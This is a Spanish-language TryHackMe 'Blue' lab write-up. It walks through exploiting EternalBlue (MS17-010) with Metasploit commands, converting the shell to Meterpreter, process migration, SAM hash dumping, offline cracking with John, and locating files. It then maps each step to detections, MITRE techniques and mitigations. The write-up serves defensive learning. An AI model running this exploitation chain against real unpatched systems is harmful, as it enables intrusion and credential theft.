# TryHackMe — Blue (EternalBlue / MS17-010)

**Fecha:** 10 de diciembre de 2026 · **Ruta:** Offensive Security / salas de red team usadas en clave defensiva
**Propósito:** recorrer la cadena completa de explotación de **EternalBlue (MS17-010)** sobre un Windows sin parchar, pero leyéndola desde el lado azul: qué ruido deja cada paso, cómo se detecta y cómo se habría cortado. La sala es de ataque; el valor para el portafolio es la **detección y mitigación**.

> Enfoque de aprendizaje y detección (Blue Team). **Sin flags ni respuestas literales de la sala**: credenciales, hashes de usuarios y rutas de banderas se omiten a propósito; acá va el método y la lógica, no las respuestas.

## 0. Evidencia

![Sala Blue completada al 100% — flags censuradas](img/blue-eternalblue-room-completada.png)

*Sala resuelta al 100%. Las banderas aparecen tapadas a propósito: se muestra el flujo y el comando de búsqueda recursiva (`dir /s /b`), no las respuestas.*

## 1. Diccionario de siglas (ES / EN)

| Sigla | Inglés | Significado |
|---|---|---|
| SMB | Server Message Block | Protocolo de compartición de archivos de Windows, puerto 445 |
| SMBv1 | SMB version 1 | La versión vieja y vulnerable del protocolo (la que explota EternalBlue) |
| RCE | Remote Code Execution | Ejecución remota de código |
| LPE | Local Privilege Escalation | Escalada local de privilegios |
| SAM | Security Account Manager | Base de hashes de cuentas locales de Windows |
| NTLM / NT hash | — | Hash de autenticación de Windows (el 4º campo del `hashdump`) |
| IoC | Indicator of Compromise | Indicador de compromiso |
| PID | Process Identifier | Número de proceso |

**Quiz de inglés técnico (responde antes de seguir):**
1. ¿Qué significa *to migrate a process* en post-explotación?
2. *Required: yes* en `show options` → ¿qué me está diciendo el módulo?
3. *Pool corruption* → ¿en qué parte de Windows ocurre y por qué importa?

## 2. Qué es EternalBlue y por qué deja SYSTEM directo

**EternalBlue** explota **MS17-010**, un fallo en **SMBv1**. El exploit provoca una **corrupción del *pool* de memoria del *kernel*** (corazón del sistema operativo). Como el código se ejecuta a nivel de *kernel*, la sesión que obtienes **ya corre como `NT AUTHORITY\SYSTEM`** — el máximo privilegio. No hay que escalar (no hace falta *privilege escalation*): entras arriba de todo.

- Vulnerabilidad = el fallo en SMBv1 (*the flaw*).
- Exploit = EternalBlue, el código que aprovecha el fallo (*the lockpick*).
- Payload = Meterpreter, lo que corre adentro una vez dentro.

Dato histórico y de contexto: MS17-010 se parchó en **marzo de 2017**. Fue la base de **WannaCry** y **NotPetya**. Que una máquina siga cayendo con esto hoy es, en sí mismo, el hallazgo Blue Team: *no estaba parchada y tenía SMBv1 vivo.*

## 3. La cadena, paso a paso

### a) Reconocimiento
```
nmap -sV -Pn <IP>
```
`-Pn` porque Windows bloquea ICMP y aparece "caído" aunque esté arriba. Lo que delata el objetivo: **puerto 445/SMB** abierto en un Windows viejo. Servicio + versión → se emparejan con la vulnerabilidad **por versión, no por adivinanza**.

### b) Explotación
```
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
show options            # ¿qué es obligatorio? → lo que tenga Required: yes sin valor
set RHOSTS <IP>         # R = Remote = la víctima
set LHOST <tu IP>       # L = Local = tú (donde escucha la shell reversa)
check                   # verifica MS17-010 SIN disparar
exploit
```
EternalBlue suele necesitar **2–3 intentos** — es normal, no es que lo hagas mal.

### c) De shell de Windows a Meterpreter
Si el payload cae en una **shell de Windows** (`C:\...>`) en vez de Meterpreter, se convierte con un módulo de post-explotación:
```
background                       # duerme la sesión (NO la cierra) y vuelve a msf >
search shell_to_meterpreter
use post/multi/manage/shell_to_meterpreter
show options
sessions                         # lista las sesiones abiertas con su ID
set SESSION <id de la shell>
run                              # crea una nueva sesión Meterpreter (otro ID)
sessions -i <nuevo id>           # -i = interact: entras a ella
```

### d) Estabilizar: `migrate`
Dentro de `meterpreter >`:
```
ps                 # lista procesos: mira columnas User y Arch
migrate <PID>      # te mudas a un proceso más estable
```
**Criterio para elegir el proceso:** `x64` **+** `NT AUTHORITY\SYSTEM`, y mejor un proceso de aplicación normal, no un `svchost` de servicio (suelen estar protegidos). Migrar hacia un proceso de **menor** privilegio (ej. `LOCAL SERVICE`) te tira **error 1300** (*"no tienes el privilegio/acceso necesario sobre ese proceso"*). Migrar puede fallar a la primera: *may take several attempts*. Si nada engancha: reintentar, re-correr la conversión o reiniciar la máquina.

### e) Botín: `hashdump`
```
getuid             # confirma NT AUTHORITY\SYSTEM
hashdump           # vuelca la SAM
```
Formato de cada línea: `usuario:RID:LM:NT:::`
- 3er campo = **LM** (`aad3b435...` = vacío/deshabilitado) → se descarta.
- 4º campo = **NT**, el que importa y el que se crackea.
- Un NT igual a `31d6cfe0d16ae931b73c59d7e0c089c0` = **contraseña vacía** (hash NT del string vacío; vale para cualquier cuenta sin clave, no es secreto de la sala).

### f) Crackeo: **John corre en Kali, no en Metasploit**
Este es el salto que más enreda. **John the Ripper NO vive en `msf >` ni en `meterpreter >`**. Es una herramienta de Kali: corre en la terminal de Linux (`kali@kali:~$`). El hash sacado de la víctima se procesa **en tu máquina**, en otra pestaña de terminal (para no perder la sesión de Metasploit):
```
john --format=nt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show --format=nt hash.txt
```
`--format=nt` forzado: si lo dejas auto-detectar, con NTLM a veces se equivoca.

### g) Buscar el botín por nombre: búsqueda recursiva en Windows

**Dónde se corre:** en la shell de Windows (prompt `C:\...>`), una vez que ya tienes acceso a la máquina.

Para ubicar archivos **por nombre** en todo el disco **no** se usa `find` — ese es el error clásico:

| Herramienta | Para qué sirve en Windows | Equivalente mental |
|---|---|---|
| `find` | Busca **texto DENTRO** de archivos | un `grep` chico |
| `dir /s /b` | Busca **archivos por su NOMBRE**, recursivo | un `find` de Linux |

Por eso `find -f flag1.*` tira `FIND: Parameter format not correct`: ni la herramienta ni la sintaxis corresponden (`find` no busca por nombre de archivo).

**El comando correcto (grábatelo):**
```cmd
dir /s /b c:\flag*.txt
```
- `c:\flag*.txt` → el **patrón**: todo lo que empiece con `flag` y termine en `.txt`. El `*` es comodín (*wildcard*).
- `/s` → *recurse subdirectories*: recorre todas las subcarpetas desde `c:\`.
- `/b` → *bare format*: lista solo la **ruta limpia**, sin encabezados ni basura.

Devuelve la **ruta** de cada archivo que calce, esté donde esté. Esa ruta la lees con `type` (el `cat` de Windows):
```cmd
type <la-ruta-que-devolvio-el-dir>
```

**Para memorizarlo:** `dir /s /b` = *buscar por nombre en todo el disco* · `type` = *leer el archivo*. El patrón `nombre*.extension` lo cambias según lo que caces (`*.kdbx`, `*.config`, `id_rsa`, etc.).

> Nota de regla: lo que ese comando **devuelve** (rutas y contenido de las banderas de la sala) son las respuestas → **no se publican**. Lo que va al portafolio es el método, no el resultado.

> Lectura SOC: un `dir /s /b` masivo o repetido sobre el disco, o lecturas secuenciales en rutas sensibles (`System32\config`, perfiles de usuario), es un patrón de **Discovery** (MITRE **T1083 — File and Directory Discovery**) que un EDR puede correlacionar con la cadena previa.

## 4. El mapa de prompts (tu punto débil, ya resuelto)

El 90% de tus enredos fue tipear el comando correcto en el prompt equivocado. Guárdate esta tabla:

| Prompt | Qué es (EN) | Qué comandos viven ahí |
|---|---|---|
| `kali@kali:~$` | Kali terminal (bash) | `john`, `nmap`, `hydra`… y desde acá lanzas `msfconsole` |
| `msf >` | Metasploit console | `search`, `use`, `set`, `exploit`, `sessions` |
| `meterpreter >` | post-exploitation session | `ps`, `migrate`, `getuid`, `getsystem`, `hashdump` |
| `C:\...>` | Windows shell (cmd) | `whoami`, `net user`, `dir`, `ipconfig` |

**Regla:** antes de tipear, mira el prompt. Tres errores clásicos que explican el prompt:
- `find` (Windows cmd) busca *texto dentro de archivos*; para buscar *por nombre* se usa `dir /s /b`.
- `search` en `msf >` busca módulos; en `meterpreter >` busca archivos (pide un *file glob*).
- `getsystem` existe en `meterpreter >`, no en `C:\...>` (ahí solo comandos de Windows).

## 5. Lectura SOC — detección (lo que un reclutador quiere ver)

### Qué deja cada paso (IoCs)
| Fase | Huella detectable |
|---|---|
| Recon | Barrido a 445/SMB desde una IP externa; muchas conexiones SMB en poco tiempo |
| Explotación EternalBlue | Tráfico **SMBv1** anómalo; patrón de paquetes de MS17-010; posible inestabilidad/crash del host |
| Shell / payload | Conexión reversa saliente a `LPORT` del atacante (clásico **4444**); proceso hijo inesperado |
| `migrate` | **Inyección en proceso remoto**: Sysmon **EID 8 (CreateRemoteThread)** y **EID 10 (ProcessAccess)** |
| `hashdump` | Acceso a la **SAM** / a LSASS; lectura de secretos de cuentas |

### MITRE ATT&CK (técnicas demostradas)
- **T1210** — Exploitation of Remote Services (EternalBlue sobre SMB).
- **T1055** — Process Injection (el `migrate`).
- **T1003.002** — OS Credential Dumping: Security Account Manager (el `hashdump`).
- **T1083** — File and Directory Discovery (la búsqueda recursiva del botín con `dir /s /b`).
- **T1110.002** — Password Cracking (John sobre el NT hash, *offline*).

### Reglas/consultas de caza
- Alertar sobre **uso de SMBv1** en la red (debería ser cero en 2026).
- Sysmon **EID 3** (network) hacia puertos de C2 típicos + **EID 8/10** sobre `lsass.exe` o procesos SYSTEM.
- Wazuh: correlación de conexión SMB entrante anómala → creación de proceso → acceso a LSASS/SAM.

## 6. Lectura SOC — mitigación

1. **Parchar MS17-010** (marzo 2017). Es la raíz; todo lo demás es secundario.
2. **Deshabilitar SMBv1** en todo el parque. No se usa; solo es superficie de ataque.
3. **Segmentación de red**: 445 no debería cruzar libremente entre segmentos ni salir a internet.
4. **Política de contraseñas**: si un NT hash cae en segundos con `rockyou`, la clave es débil. En un informe: *"contraseña de la cuenta crackeable con wordlist estándar → política de contraseñas insuficiente (T1110)."*
5. **EDR / Defender** activo: bloquea payloads conocidos y detecta inyección de procesos.

## 7. Hallazgo Blue Team (resumen para informe)

> Host Windows con **SMBv1 habilitado y sin el parche MS17-010**, explotable vía EternalBlue con ejecución de código a nivel *kernel* → acceso inmediato como `SYSTEM` sin escalada. Post-explotación: inyección de proceso (`migrate`) y volcado de la SAM; una de las cuentas locales usaba una contraseña presente en diccionarios públicos (crackeo *offline* en segundos). **Riesgo: crítico.** Remediación: parche MS17-010, baja de SMBv1, segmentación de 445 y refuerzo de política de contraseñas.

## 8. Preguntas de repaso (sin respuestas literales)

1. ¿Por qué EternalBlue deja `SYSTEM` sin necesidad de escalar privilegios?
2. ¿Qué diferencia hay entre `background` y cerrar una sesión?
3. Te sale `migrate` con **error 1300** tres veces seguidas. ¿Qué dos columnas de `ps` revisas y qué buscas en ellas?
4. ¿Por qué `john` no corre dentro de `meterpreter >`?
5. En el `hashdump`, ¿cuál de los cuatro campos de la línea se crackea y por qué el 3º se descarta?
6. Nombra **dos** detecciones Sysmon que levantaría el paso de `migrate`.

## 9. Errores propios (lo que me costó, para no repetirlo)

- Usé `find -f` en Windows para buscar una bandera → es la herramienta equivocada; en Windows es `dir /s /b`.
- Tipeé `search` en `meterpreter >` esperando módulos → ahí busca archivos. El prompt manda.
- Migré a procesos `LOCAL SERVICE` → error 1300. Lección: leer la columna **User** y confirmar `SYSTEM` + `x64` **antes** de migrar.
- Intenté crackear "dentro de Metasploit" → John vive en la terminal de Kali, afuera. Son dos mundos: Metasploit para moverte en la víctima, John para procesar el botín en tu máquina.
